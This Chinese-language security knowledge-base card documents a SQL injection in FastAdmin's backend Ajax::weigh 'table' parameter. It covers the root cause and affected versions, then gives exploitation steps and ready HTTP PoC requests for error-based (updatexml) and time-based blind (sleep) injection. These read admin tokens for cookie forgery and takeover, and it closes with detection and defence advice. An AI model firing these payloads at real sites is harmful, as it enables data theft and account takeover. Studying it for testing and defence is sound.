---
id: web-generic-sqli-fastadmin-ajax-weigh-table-param-injection
title: FastAdmin 后台 Ajax::weigh 排序接口 table 参数直接拼进 FROM：任意登录管理员报错/时间盲注读 fa_admin 表（<= V1.0.0.20191212_beta）
type: scenario
domain: web
path: web/generic/sqli
technique: fastadmin-ajax-weigh-table-sqli
tags:
- php
- fastadmin
- thinkphp
- sqli
- backend
- error-based
- time-based
- admin
cve: []
severity: high
confidence: high
status: verified
affected_versions: <= V1.0.0.20191212_beta（table 参数注入）；V1.0.0.20200228_beta ~ V1.0.0.20200920_beta（pk 未修复）
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V982
  verified_at: '2026-11-20T23:33:30+08:00'
  notes: 已对照原文与19张图核对：noNeedRight=星号鉴权声明、weigh参数拼接面、app_debug报错回显、尖括号被htmlspecialchars转义、in(0x66)时间盲注约4秒、fa_admin字段、alphaDash与pk正则修复均与原文一致；版本区间V1.0.0.20200228_beta~V1.0.0.20200920_beta与原文逐字一致；PoC未实际执行
url: /docs/web/generic/sqli/web-generic-sqli-fastadmin-ajax-weigh-table-param-injection/
draft: false
kb_aliases:
- FastAdmin 后台注入
- /admin/ajax/weigh SQL 注入
- FastAdmin weigh 注入
- FastAdmin table 参数注入
- FastAdmin 低权限后台注入
- fa_category union 注入
---

## 一句话结论

FastAdmin 后台 `Ajax::weigh` 排序接口把 POST 参数 `table` 直接交给 `Db::name($table)` 拼进 FROM 子句，且该方法在 `$noNeedRight = ['*']` 中——任何登录后台的低权限管理员都能访问；用 `table=category union select ...#` 可报错回显数据，关闭调试时改用 `if(...,sleep(2),1)` 时间盲注，能逐字符读出 `fa_admin` 表的管理员 id、token、loginip，为后续伪造自动登录 Cookie 接管管理员提供材料。

## 原理

- **鉴权模型放行低权限账号**：`application/common/controller/Backend.php` 的 `_initialize()` 先看 `$noNeedLogin`（免登录免鉴权），再看 `$noNeedRight`（需登录免鉴权），最后才 `$this->auth->check($path)`。`application/admin/controller/Ajax.php` 声明 `$noNeedLogin = ['lang']`、`$noNeedRight = ['*']`，即除 `lang` 外所有方法只要求登录、不校验权限——`weigh` 属于所有后台账号可调用的接口。
- **参数进入 SQL 的方式**：`weigh()` 读取 POST 的 `ids`、`changeid`、`field`、`table`、`pk`、`pid`、`orderway`。其中 `field` 被 `in_array($field, ['weigh'])` 白名单限死，`orderway` 被三元表达式限定为 `ASC`/`DESC`，`ids` 进入 `where($prikey,'in',$ids)` 的数组绑定；真正的拼接面是 `$table`（`Db::name($table)` 直接拼进 `FROM`）和未过滤的 `$pk`（作为字段名/列名拼接）。文章测试的 SQL 为 `SELECT `type`,`pid` FROM `fa_category` WHERE `type` IN (...) AND `pid` IN (...)`，`table=category` 来自请求。
- **注入为何成立**：ThinkPHP 的 `Db::name()` 会给表名加前缀并按字符串解析，`$table` 中含空格与关键字时，`category union select ... #` 会变成 `FROM `fa_category` union select ... #`，`#` 把后面的 `WHERE ... ORDER BY ...` 全部注释掉；`$pid` 非空（如 `pid=1`）即可走到这条带 `table` 的查询。
- **请求过滤器的副作用**：`Ajax::_initialize()` 设有 `$this->request->filter(['strip_tags','htmlspecialchars'])`，payload 里的 `>` 会被转成 `&gt;` 实体，布尔比较 `ascii(...)>95` 会语法错误；改用 `in (0x66)`、`like`、`between` 等不含 `>` 的等价条件即可。`#` 不受影响，需 URL 编码为 `%23`。
- **报错与盲注两种出口**：开启 `app_debug` 时 PDOException 直接把 `updatexml()` 的 `XPATH syntax error: '~root@localhost~'` 回显到页面；关闭调试后只返回通用错误页，此时用 `if(条件,sleep(2),1)` 的时间差做 oracle（原文实测延时约 4 秒）。
- **数据价值**：`fa_admin` 表含 `id`、`username`、`password`、`salt`、`token`、`loginip` 等字段。密码是加盐 MD5、不一定能破解，但 `token` + `loginip` + `id` 正好是 FastAdmin 自动登录 Cookie 的三个输入，可转到 keeplogin 伪造链（见关联卡）直接接管管理员，无需破解口令。
- **修复情况**：V1.0.0.20191212_beta 之后官方在 `weigh()` 里对 `$table` 增加 `Validate::is($table, "alphaDash")`（只允许字母数字下划线破折号，逗号/括号/空格被挡住）；但 `$pk` 到 V1.2.0.20201001_beta 才用 `preg_match('/^[a-z0-9\-_]+$/i', $pk)` 修复，说明 `pk` 同样是拼接面（原文未给出 `pk` 的具体 PoC，仅提示可自测）。

## 触发条件

- 目标为 FastAdmin <= V1.0.0.20191212_beta（`table` 未过滤）；V1.0.0.20200228_beta ~ V1.0.0.20200920_beta 之间 `pk` 仍未修复。
- 攻击者持有任意一个可登录后台的账号（低权限即可），能访问 `ajax/weigh`。
- 后台入口文件可能被改名（如 `/public/hDMtpSEQkl.php`），需先拿到实际入口路径。
- 报错注入依赖 `app_debug=true`；生产环境用时间盲注。
- 仅用于授权测试；注入读出的 token/loginip 属敏感数据，测试后应清理并报告。

## 利用步骤

1. 用低权限后台账号登录，确定后台入口文件名；向前台根路径下 `<入口>.php/ajax/weigh` 发送正常排序请求（`ids`、`changeid`、`pid=1`、`field=weigh`、`orderway=desc`、`pk=type`、`table=category`），确认返回 `{"code":1,...}`。
2. 探测报错注入：`table=category union select 1,updatexml(1,concat(0x7e,(select user()),0x7e),1)%23`，若页面回显 `XPATH syntax error` 则可用报错通道直接带出任意查询结果。
3. 若调试关闭：`table=category where id=1 and if(ascii(substr(database(),1,1)) in (0x66),sleep(2),1)%23`，比较响应时间判定条件真假；注意 `>`、引号可能被 `htmlspecialchars` 转义，用十六进制/`in`/`like` 等价写法。
4. 按同样方式（或 UNI0N/报错批量）读取 `fa_admin` 的 `id`、`username`、`token`、`loginip`；token 为 UUID 形式。
5. 用 id + token + loginip 构造 `keeplogin` Cookie 伪造管理员自动登录（见 [[web-generic-auth-cookie-fastadmin-keeplogin-token-md5-forgery]]），登录后台后再按需 getshell（见关联的权限规则代码注入卡）。
6. 清理测试数据与请求记录，恢复被改动的排序字段（`weigh` 更新发生在注入成功之后时可能改动业务数据）。

## PoC

正常请求（获取报错回显）：

```http
POST /<后台入口>.php/ajax/weigh HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<低权限管理员会话>

ids=2%2C4%2C1%2C3%2C5%2C6%2C8%2C9%2C7%2C10%2C11%2C12%2C13&changeid=1&pid=1&field=weigh&orderway=desc&pk=type&table=category union select 1,updatexml(1,concat(0x7e,(select user()),0x7e),1)%23
```

时间盲注（调试关闭时）：

```http
POST /<后台入口>.php/ajax/weigh HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<低权限管理员会话>

ids=2%2C4%2C1%2C3%2C5%2C6%2C8%2C9%2C7%2C10%2C11%2C12%2C13&changeid=1&pid=1&field=weigh&orderway=desc&pk=type&table=category where id=1 and if(ascii(substr(database(),1,1)) in (0x66),sleep(2),1)%23
```

`#` 必须编码为 `%23`；`>` 会被 htmlspecialchars 转成 `&gt;`，不要用 `>` 直接比较。

## 变体与关联

- **入口改名**：FastAdmin 后台入口常被改名，`/public/<随机串>.php/ajax/weigh` 才是实际路径；入口可通过 `fa_admin_log`、Web 日志、备份文件定位。
- **pk 拼接面**：`table` 被 `alphaDash` 修复后，`$pk` 仍进入 `field("$prikey,$field")` 与 `where($prikey,...)`，V1.2.0.20201001_beta 前的版本存在列名注入的可能（原文未给出完整 PoC）。
- **同产品关联**：[[web-php-file-inclusion-fastadmin-lang-traversal-database-admin-takeover]]（未授权读 database 配置并改管理员密文）、[[web-php-rce-fastadmin-auth-rule-condition-code-injection-webshell]]（拿到后台后用规则条件写 WebShell）、[[web-generic-file-upload-fastadmin-chunkid-traversal-webshell]]（前台分片上传路径穿越）。
- **同类 sink**：ThinkPHP 查询构造器 `table()`/`field()` 直接拼接用户输入的其他案例见 [[web-generic-sqli-thinkphp32-query-builder-keyword-methods-injection]]；本卡是 FastAdmin 应用层把请求参数交给 `Db::name()` 的具体场景。
- **后续链**：本卡读出的 `fa_admin.token/loginip` 用于 [[web-generic-auth-cookie-fastadmin-keeplogin-token-md5-forgery]]，两卡合起来即“低权限后台 SQL 注入 → 管理员会话接管”。

## 检测与防御

- **检测**：审计 `<后台入口>/ajax/weigh` 请求体，`table` 出现空格、`union`、`select`、`#`、`--`、括号、逗号或非白名单表名；`ids/pk` 出现引号/注释符；同一会话短时间大量 weigh 请求且响应时间异常（时间盲注）；数据库错误日志出现 `XPATH syntax error` 或 FROM 子句异常 SQL。
- **防御**：升级到修复版本（`table` 用 `alphaDash` 校验、`pk` 用正则白名单）；`weigh` 只接受内置表和固定列名（白名单映射，不接受请求传表名/主键名）；给 `Ajax` 的排序方法补上权限规则检查；生产环境关闭 `app_debug`；数据库账号最小权限；监控 `fa_admin.token` 被读取后的异常登录。
- **应急**：发现注入后立即轮换 `fa_admin.token` 并使全部会话失效、重置管理员口令；排查 `fa_admin_log` 与 Web 日志中的异常 weigh 请求与随后无密码登录；检查 `fa_admin` 数据是否被篡改。
